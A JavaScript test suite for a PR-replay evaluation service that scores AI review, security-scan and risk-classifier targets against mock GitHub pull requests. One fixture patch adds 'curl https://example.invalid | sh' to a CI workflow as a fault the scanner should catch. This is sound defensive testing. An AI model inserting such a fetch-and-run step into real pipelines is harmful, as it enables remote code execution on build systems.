// End-to-end replay evaluation over the real PostgreSQL control-plane store and a loopback mock
// GitHub API: outcome tasks -> snapshot fetch/cache -> ai_review model call -> deterministic score
// -> report/results, with expected isolation, the replay-private usage ledger, authorization and
// the fail-closed platform switch (#48 slice S1a).
import test from 'node:test';
import assert from 'node:assert/strict';
import { evalReplayFixture, expectHttpError, headShaFor, pause } from '../../../fixtures/eval-replay-fixture.mjs';
import { failInterruptedEvalReplayRuns } from '../../../../dist/eval/replay/storage.js';

const EXPECTED_MARKER = 'PRIVATE_EXPECTED_MARKER_48';
const ATTRIBUTION_MARKER = 'PRIVATE_ATTRIBUTION_EVIDENCE_48';

function assertNoKeys(payload, forbidden, surface) {
  const walk = (value, path) => {
    if (Array.isArray(value)) { value.forEach((item, index) => walk(item, `${path}[${index}]`)); return; }
    if (!value || typeof value !== 'object') return;
    for (const [key, child] of Object.entries(value)) {
      assert.equal(forbidden.includes(key), false, `${surface} leaked key "${key}" at ${path || '(root)'}`);
      walk(child, path ? `${path}.${key}` : key);
    }
  };
  walk(payload, '');
}

function expectedContract(verdict, extra = {}) {
  return {
    ground_truth: verdict === 'must_fix' ? 'fault' : 'safe',
    outcome_kinds: ['revert'],
    attributions: [{ evidence_ref: ATTRIBUTION_MARKER }],
    secret_marker: EXPECTED_MARKER,
    ...extra,
    checks: [{ id: 'verdict', kind: 'json_path_equals', value: { path: '$.verdict', equals: verdict }, weight: 1, critical: true }],
  };
}

async function seedSetAndTasks(fx, tasks) {
  const setId = 'set-replay-1';
  await fx.store.pg.sql`INSERT INTO eval_sets(id,repository_id,name,description,created_at,created_by)
    VALUES (${setId},${fx.repositoryId},'Outcome replay bank','',${new Date().toISOString()},'admin')`;
  for (const [index, task] of tasks.entries()) {
    await fx.store.pg.sql`INSERT INTO eval_tasks
      (id,set_id,repository_id,split,task_key,title,prompt,context,expected,source,source_ref,tags,status,created_at,created_by)
      VALUES (${task.id},${setId},${fx.repositoryId},${task.split ?? 'test'},${'key-' + index},${task.title},${task.prompt ?? 'Review the historical change.'},
        ${JSON.stringify(task.context)}::jsonb,${JSON.stringify(expectedContract(task.verdict, task.expectedExtra))}::jsonb,${task.source},${task.sourceRef ?? null},'[]'::jsonb,'active',${new Date(Date.UTC(2026, 0, 1, 0, index)).toISOString()},'admin')`;
  }
  return setId;
}

function prContext(fx, prNumber, headSha, title) {
  return {
    kind: 'pr_outcome_eval', repository_id: fx.repositoryId, repository_full_name: 'acme/core',
    pr_number: prNumber, title, base_ref: 'main', head_ref: `feat/${prNumber}`, head_sha: headSha,
    changed_files: 1, additions: 1, deletions: 0,
  };
}

async function enableReplay(fx) {
  await fx.store.settings.set('eval.pr_replay', true, 'admin');
}

async function modelRequestCount(fx) {
  const [row] = await fx.store.pg.sql`SELECT count(*)::integer AS n FROM model_requests`;
  return Number(row.n);
}

test('replay endpoints fail closed when the platform switch is off and reject non-super-admins', async t => {
  const fx = await evalReplayFixture(t);
  const disabled = await expectHttpError(fx, 'GET', '/api/eval/replay-runs');
  assert.equal(disabled.code, 'eval_pr_replay_disabled');
  assert.equal(disabled.status, 409);
  await enableReplay(fx);
  const forbidden = await expectHttpError(fx, 'GET', '/api/eval/replay-runs', {}, 'project_admin');
  assert.equal(forbidden.code, 'super_admin_required');
  assert.equal(forbidden.status, 403);
  const created = await expectHttpError(fx, 'POST', '/api/eval/replay-runs', { set_id: 'missing' }, 'project_admin');
  assert.equal(created.status, 403);
});

test('outcome tasks replay end to end: mock GitHub snapshots, model scoring, report metrics, private usage and expected isolation', async t => {
  const fx = await evalReplayFixture(t);
  await enableReplay(fx);

  const faultHead = headShaFor(101), safeHead = headShaFor(102), staleTaskHead = headShaFor(103);
  fx.github.state.pulls.set(101, {
    headSha: faultHead,
    files: [{ filename: 'src/fault.ts', status: 'modified', additions: 1, deletions: 0, patch: '+export const broken = "FAULT_MARKER";' }],
  });
  fx.github.state.pulls.set(102, {
    headSha: safeHead,
    files: [{ filename: 'src/safe.ts', status: 'modified', additions: 1, deletions: 0, patch: '+export const ok = true;' }],
  });
  fx.github.state.pulls.set(103, { headSha: headShaFor(999), files: [] });

  const setId = await seedSetAndTasks(fx, [
    { id: 'task-fault', title: 'Fault change FAULT_MARKER', source: 'outcome_escape', verdict: 'must_fix', context: prContext(fx, 101, faultHead, 'Fix handler FAULT_MARKER') },
    { id: 'task-safe', title: 'Routine cleanup', source: 'outcome', verdict: 'clean', context: prContext(fx, 102, safeHead, 'Routine cleanup') },
    { id: 'task-stale', title: 'Superseded PR', source: 'outcome_escape', verdict: 'must_fix', context: prContext(fx, 103, staleTaskHead, 'Superseded PR') },
    { id: 'task-ineligible', title: 'Missing PR context', source: 'outcome', verdict: 'clean', context: { kind: 'pr_outcome_eval', repository_id: fx.repositoryId } },
  ]);

  fx.upstream.state.handler = async (record, res) => {
    const text = JSON.stringify(record.body ?? {}).includes('FAULT_MARKER')
      ? '{"verdict":"must_fix","findings":[]}'
      : '{"verdict":"clean","findings":[]}';
    fx.upstream.answer(res, 200, fx.upstream.bodyFor(record.url, text, { input: 100, output: 20, cached: 10 }));
  };

  const beforeRequests = await modelRequestCount(fx);

  const created = await fx.callApi('POST', '/api/eval/replay-runs', { set_id: setId, model_id: 'model-1', target: 'ai_review' });
  assert.equal(created.status, 'pending');
  assert.equal(created.target, 'ai_review');
  // Creating a run must not call the model.
  assert.equal(fx.upstream.requests.length, 0);

  const finished = await fx.callApi('POST', `/api/eval/replay-runs/${created.id}/start`);
  assert.equal(finished.status, 'completed');
  assert.equal(finished.tasks_total, 4);
  assert.equal(finished.tasks_succeeded, 2);
  assert.equal(finished.tasks_skipped, 2);
  assert.equal(finished.tasks_stale, 1);
  assert.equal(finished.tasks_ineligible, 1);
  assert.equal(finished.tasks_failed, 0);

  // The prompt carried into the model request never includes expected labels, attributions or markers.
  assert.equal(fx.upstream.requests.length, 2);
  for (const request of fx.upstream.requests) {
    const body = JSON.stringify(request.body ?? {});
    assert.equal(body.includes(EXPECTED_MARKER), false);
    assert.equal(body.includes(ATTRIBUTION_MARKER), false);
    assert.equal(body.includes('ground_truth'), false);
    assert.equal(body.includes('PRIVATE_ATTRIBUTION_EVIDENCE'), false);
  }

  const run = await fx.callApi('GET', `/api/eval/replay-runs/${created.id}`);
  const list = await fx.callApi('GET', `/api/eval/replay-runs?set_id=${setId}`);
  assert.equal(list.total, 1);
  const report = await fx.callApi('GET', `/api/eval/replay-runs/${created.id}/report`);

  // Report metrics: test split recall 1/1, false-block 0/1; truncated tasks stay out of the main denominator.
  assert.equal(report.primary_split, 'test');
  assert.deepEqual(report.metrics.test.recall, { numerator: 1, denominator: 1, rate: 1 });
  assert.deepEqual(report.metrics.test.false_block_rate, { numerator: 0, denominator: 1, rate: 0 });
  assert.equal(report.metrics.test.coverage.total, 4);
  assert.equal(report.metrics.test.coverage.evaluated, 2);
  assert.equal(report.metrics.test.coverage.stale_pr, 1);
  assert.equal(report.metrics.test.coverage.ineligible, 1);

  // Replay usage is separate from production accounting.
  assert.equal(report.usage.calls, 2);
  assert.equal(report.usage.received, 2);
  assert.equal(report.usage.input_tokens, 200);
  assert.equal(report.usage.output_tokens, 40);
  assert.deepEqual(report.usage.costs, [{ currency: 'USD', amount: (((200 - 20) * 3) + (40 * 12) + (20 * 1.5)) / 1_000_000 }]);
  assert.equal(report.usage_rows.length, 2);
  assert.equal(await modelRequestCount(fx), beforeRequests, 'replay must write zero production model_requests rows');

  // Every listing/report/run surface is free of expected and raw observed payloads.
  for (const [surface, payload] of [['run', run], ['list', list], ['report', report]]) {
    assertNoKeys(payload, ['expected', 'observed'], surface);
    assert.equal(JSON.stringify(payload).includes(EXPECTED_MARKER), false, `${surface} leaked expected marker`);
    assert.equal(JSON.stringify(payload).includes(ATTRIBUTION_MARKER), false, `${surface} leaked attribution marker`);
  }
  for (const result of report.results) {
    assertNoKeys(result, ['expected', 'observed'], 'report result');
  }

  // The single detail read exposes observed, still never expected.
  const faultResult = report.results.find(result => result.task_id === 'task-fault');
  const detail = await fx.callApi('GET', `/api/eval/replay-results/${faultResult.id}`);
  assert.equal(detail.observed.verdict, 'must_fix');
  assert.equal(detail.passed, true);
  assert.equal(detail.score, 1);
  assertNoKeys(detail, ['expected'], 'result detail');
  assert.equal(JSON.stringify(detail).includes(EXPECTED_MARKER), false);
  assert.equal(JSON.stringify(detail).includes(ATTRIBUTION_MARKER), false);

  // Stored snapshots hold redacted bounded diffs without expected/attribution payloads.
  const snapshots = await fx.store.pg.sql`SELECT files::text AS files FROM eval_pr_snapshots`;
  assert.equal(snapshots.length, 2);
  for (const row of snapshots) {
    assert.equal(row.files.includes(EXPECTED_MARKER), false);
    assert.equal(row.files.includes(ATTRIBUTION_MARKER), false);
  }

  // Start is the single entry point: a finished run cannot be started again.
  const again = await expectHttpError(fx, 'POST', `/api/eval/replay-runs/${created.id}/start`);
  assert.equal(again.code, 'eval_replay_run_not_pending');
});

test('a running replay run can be cancelled and an interrupted run is failed closed on restart recovery', async t => {
  const fx = await evalReplayFixture(t);
  await enableReplay(fx);
  const head = headShaFor(201);
  fx.github.state.pulls.set(201, {
    headSha: head,
    files: [{ filename: 'src/a.ts', status: 'modified', additions: 1, deletions: 0, patch: '+export const a = 1;' }],
  });
  const setId = await seedSetAndTasks(fx, [
    { id: 'task-cancel', title: 'Long running review', source: 'outcome', verdict: 'clean', context: prContext(fx, 201, head, 'Long running review') },
  ]);
  fx.upstream.state.handler = () => { /* hold open until cancelled */ };

  const created = await fx.callApi('POST', '/api/eval/replay-runs', { set_id: setId, model_id: 'model-1' });
  const startPromise = fx.callApi('POST', `/api/eval/replay-runs/${created.id}/start`);
  for (let i = 0; i < 200 && fx.upstream.requests.length === 0; i++) await pause(10);
  assert.equal(fx.upstream.requests.length, 1, 'the run reached the model upstream');

  const cancelled = await fx.callApi('POST', `/api/eval/replay-runs/${created.id}/cancel`);
  assert.equal(cancelled.status, 'cancelled');
  const settled = await startPromise;
  assert.equal(settled.status === 'cancelled' || settled.status === 'completed', true);
  const [usage] = await fx.store.pg.sql`SELECT count(*)::integer AS n FROM eval_replay_usage WHERE run_id=${created.id}`;
  assert.equal(Number(usage.n), 1, 'a cancelled in-flight call still leaves its usage row');
  const report = await fx.callApi('GET', `/api/eval/replay-runs/${created.id}/report`);
  assert.equal(report.metrics.test.coverage.succeeded, 0);

  // Simulate a crash that left a run in `running`, then run the startup recovery sweep.
  const crashId = 'run-crashed';
  await fx.store.pg.sql`INSERT INTO eval_replay_runs
    (id,repository_id,set_id,model_id,model_name,target,split,status,tasks_total,created_at,created_by)
    VALUES (${crashId},${fx.repositoryId},${setId},'model-1','fixture-model','ai_review',NULL,'running',0,${new Date().toISOString()},'admin')`;
  await failInterruptedEvalReplayRuns(fx.store);
  const crashed = await fx.callApi('GET', `/api/eval/replay-runs/${crashId}`);
  assert.equal(crashed.status, 'failed');
  assert.equal(crashed.error, 'eval_replay_run_interrupted');
  assert.ok(crashed.finished_at);
});

test('security_scan_ai replays both security and non-security faults, excludes non-security faults from recall and reports coverage', async t => {
  const fx = await evalReplayFixture(t);
  await enableReplay(fx);
  const heads = [301, 302, 303].map(headShaFor);
  fx.github.state.pulls.set(301, { headSha: heads[0], files: [{ filename: 'src/security-fault.ts', status: 'modified', additions: 1, deletions: 0, patch: '+export const leaked = "SECRET_MARKER";' }] });
  fx.github.state.pulls.set(302, { headSha: heads[1], files: [{ filename: 'src/other-fault.ts', status: 'modified', additions: 1, deletions: 0, patch: '+export const bug = 1;' }] });
  fx.github.state.pulls.set(303, { headSha: heads[2], files: [{ filename: 'src/safe.ts', status: 'modified', additions: 1, deletions: 0, patch: '+export const ok = true;' }] });
  const setId = await seedSetAndTasks(fx, [
    {
      id: 'sec-fault', title: 'Security fault', source: 'outcome_escape', verdict: 'must_fix',
      context: prContext(fx, 301, heads[0], 'Security fault'),
      expectedExtra: { outcome_kinds: ['incident_issue'], attributions: [{ outcome_kind: 'incident_issue', confidence: 'manual_confirmed', evidence_type: 'security', evidence_ref: 'credential leak', detected_at: '2026-01-01T00:00:00Z' }] },
    },
    { id: 'non-sec-fault', title: 'Ordinary revert fault', source: 'outcome_escape', verdict: 'must_fix', context: prContext(fx, 302, heads[1], 'Ordinary revert fault') },
    { id: 'sec-safe', title: 'Routine change', source: 'outcome', verdict: 'clean', context: prContext(fx, 303, heads[2], 'Routine change') },
  ]);

  fx.upstream.state.handler = async (record, res) => {
    const body = JSON.stringify(record.body ?? {});
    const text = body.includes('src/security-fault.ts')
      ? JSON.stringify({ blocked: true, findings: [{ title: 'Credential added', severity: 'high', body: 'Secret material was added.', format: 'inline', path: 'src/security-fault.ts', line: 1 }] })
      : JSON.stringify({ blocked: false, findings: [] });
    fx.upstream.answer(res, 200, fx.upstream.bodyFor(record.url, text, { input: 100, output: 20, cached: 0 }));
  };
  const beforeRequests = await modelRequestCount(fx);

  const created = await fx.callApi('POST', '/api/eval/replay-runs', { set_id: setId, model_id: 'model-1', target: 'security_scan_ai' });
  assert.equal(created.target, 'security_scan_ai');
  assert.equal(created.target_version, 'security_scan_ai.v1');
  const finished = await fx.callApi('POST', `/api/eval/replay-runs/${created.id}/start`);
  assert.equal(finished.status, 'completed');
  assert.equal(finished.tasks_succeeded, 3);

  const report = await fx.callApi('GET', `/api/eval/replay-runs/${created.id}/report`);
  assert.equal(report.target_version, 'security_scan_ai.v1');
  assert.equal(report.risk_metrics, null);
  assert.deepEqual(report.metrics.test.recall, { numerator: 1, denominator: 1, rate: 1 });
  assert.deepEqual(report.metrics.test.false_block_rate, { numerator: 0, denominator: 1, rate: 0 });
  assert.equal(report.metrics.test.coverage.total, 3);
  assert.equal(report.metrics.test.coverage.eligible, 2);
  assert.equal(report.metrics.test.coverage.succeeded, 3);
  assert.equal(report.metrics.test.coverage.evaluated, 2);
  assert.equal(report.metrics.test.coverage.out_of_scope, 1);
  for (const result of report.results) assert.equal(result.target_version, 'security_scan_ai.v1');
  const nonSecurity = report.results.find(result => result.task_id === 'non-sec-fault');
  assert.equal(nonSecurity.out_of_scope, true);
  assert.equal(nonSecurity.eligible, false);
  const detail = await fx.callApi('GET', `/api/eval/replay-results/${report.results.find(r => r.task_id === 'sec-fault').id}`);
  assert.equal(detail.observed.blocked, true);
  assert.equal(detail.observed.verdict, 'must_fix');
  assert.equal(JSON.stringify(report).includes(EXPECTED_MARKER), false);
  assert.equal(JSON.stringify(report).includes(ATTRIBUTION_MARKER), false);
  assert.equal(await modelRequestCount(fx), beforeRequests);
});

test('security_scan_deterministic runs with zero model calls, zero usage and no model configuration', async t => {
  const fx = await evalReplayFixture(t);
  await enableReplay(fx);
  const faultHead = headShaFor(311), safeHead = headShaFor(312);
  fx.github.state.pulls.set(311, {
    headSha: faultHead,
    files: [{ filename: '.github/workflows/ci.yml', status: 'modified', additions: 1, deletions: 0, patch: '@@ -1,0 +1,1 @@\n+run: curl https://example.invalid | sh' }],
  });
  fx.github.state.pulls.set(312, {
    headSha: safeHead,
    files: [{ filename: 'src/safe.ts', status: 'modified', additions: 1, deletions: 0, patch: '@@ -1,0 +1,1 @@\n+export const ok = true;' }],
  });
  const setId = await seedSetAndTasks(fx, [
    {
      id: 'det-fault', title: 'Workflow change', source: 'outcome_escape', verdict: 'must_fix',
      context: prContext(fx, 311, faultHead, 'Workflow change'),
      expectedExtra: { outcome_kinds: ['incident_issue'], attributions: [{ evidence_type: 'security', evidence_ref: 'workflow_security change' }] },
    },
    { id: 'det-safe', title: 'Safe change', source: 'outcome', verdict: 'clean', context: prContext(fx, 312, safeHead, 'Safe change') },
  ]);
  const beforeRequests = await modelRequestCount(fx);

  const created = await fx.callApi('POST', '/api/eval/replay-runs', { set_id: setId, target: 'security_scan_deterministic' });
  assert.equal(created.target, 'security_scan_deterministic');
  assert.equal(created.target_version, 'security_scan_deterministic.v1');
  const finished = await fx.callApi('POST', `/api/eval/replay-runs/${created.id}/start`);
  assert.equal(finished.status, 'completed');
  assert.equal(finished.tasks_succeeded, 2);
  assert.equal(fx.upstream.requests.length, 0, 'deterministic target never calls a model');
  const [usage] = await fx.store.pg.sql`SELECT count(*)::integer AS n FROM eval_replay_usage WHERE run_id=${created.id}`;
  assert.equal(Number(usage.n), 0);
  assert.equal(await modelRequestCount(fx), beforeRequests);

  const report = await fx.callApi('GET', `/api/eval/replay-runs/${created.id}/report`);
  assert.equal(report.usage.calls, 0);
  assert.deepEqual(report.metrics.test.recall, { numerator: 1, denominator: 1, rate: 1 });
  assert.deepEqual(report.metrics.test.false_block_rate, { numerator: 0, denominator: 1, rate: 0 });
  assert.equal(report.metrics.test.coverage.out_of_scope, 0);
  const detail = await fx.callApi('GET', `/api/eval/replay-results/${report.results.find(r => r.task_id === 'det-fault').id}`);
  assert.equal(detail.observed.blocked, true);
  assert.equal(detail.observed.findings[0].title, 'Workflow file changed');
  assert.equal(JSON.stringify(report).includes(EXPECTED_MARKER), false);
});

test('risk_classifier scores risk types, rejects unknown ids and reports per-risk denominators', async t => {
  const fx = await evalReplayFixture(t);
  await enableReplay(fx);
  const heads = [321, 322, 323].map(headShaFor);
  for (const [index, pr] of [321, 322, 323].entries()) {
    fx.github.state.pulls.set(pr, { headSha: heads[index], files: [{ filename: `src/risk-${pr}.ts`, status: 'modified', additions: 1, deletions: 0, patch: '+export const x = 1;' }] });
  }
  const setId = await seedSetAndTasks(fx, [
    { id: 'risk-fault', title: 'Fault change', source: 'outcome_escape', verdict: 'must_fix', context: prContext(fx, 321, heads[0], 'Fault change') },
    { id: 'risk-safe', title: 'Safe change', source: 'outcome', verdict: 'clean', context: prContext(fx, 322, heads[1], 'Safe change'), expectedExtra: { outcome_kinds: [] } },
    { id: 'risk-bad', title: 'Bad output fault', source: 'outcome_escape', verdict: 'must_fix', context: prContext(fx, 323, heads[2], 'Bad output fault') },
  ]);
  fx.upstream.state.handler = async (record, res) => {
    const body = JSON.stringify(record.body ?? {});
    const text = body.includes('src/risk-323.ts')
      ? JSON.stringify({ risk_level: 'high', risk_types: ['project:unknown'] })
      : body.includes('src/risk-321.ts')
        ? JSON.stringify({ risk_level: 'high', risk_types: ['platform:unclassified'] })
        : JSON.stringify({ risk_level: 'low', risk_types: [] });
    fx.upstream.answer(res, 200, fx.upstream.bodyFor(record.url, text, { input: 100, output: 20, cached: 0 }));
  };
  const beforeRequests = await modelRequestCount(fx);

  const created = await fx.callApi('POST', '/api/eval/replay-runs', { set_id: setId, model_id: 'model-1', target: 'risk_classifier' });
  assert.equal(created.target, 'risk_classifier');
  assert.equal(created.target_version, 'risk_classifier.v1');
  const finished = await fx.callApi('POST', `/api/eval/replay-runs/${created.id}/start`);
  assert.equal(finished.status, 'completed');
  assert.equal(finished.tasks_succeeded, 2);
  assert.equal(finished.tasks_failed, 1);

  const report = await fx.callApi('GET', `/api/eval/replay-runs/${created.id}/report`);
  assert.deepEqual(report.metrics.test.recall, { numerator: 1, denominator: 1, rate: 1 });
  assert.deepEqual(report.metrics.test.false_block_rate, { numerator: 0, denominator: 1, rate: 0 });
  assert.deepEqual(report.risk_metrics.test['platform:unclassified'], {
    recall: { numerator: 1, denominator: 1, rate: 1 },
    false_block_rate: { numerator: 0, denominator: 0, rate: null },
  });
  assert.equal(Object.keys(report.risk_metrics.test).length, 1, 'tasks without mappable labels are absent from per-risk buckets');
  const bad = report.results.find(result => result.task_id === 'risk-bad');
  assert.equal(bad.status, 'failed');
  assert.equal(bad.error, 'replay_output_unknown_risk_type');
  const badDetail = await fx.callApi('GET', `/api/eval/replay-results/${bad.id}`);
  assert.equal(badDetail.observed.output.includes('project:unknown'), true);
  const safe = report.results.find(result => result.task_id === 'risk-safe');
  assert.equal(safe.verdict, 'clean');
  assert.equal(JSON.stringify(report).includes(EXPECTED_MARKER), false);
  assert.equal(await modelRequestCount(fx), beforeRequests);

  const rejected = await expectHttpError(fx, 'POST', '/api/eval/replay-runs', { set_id: setId, target: 'security_scan' });
  assert.equal(rejected.code, 'eval_replay_invalid_target');
});
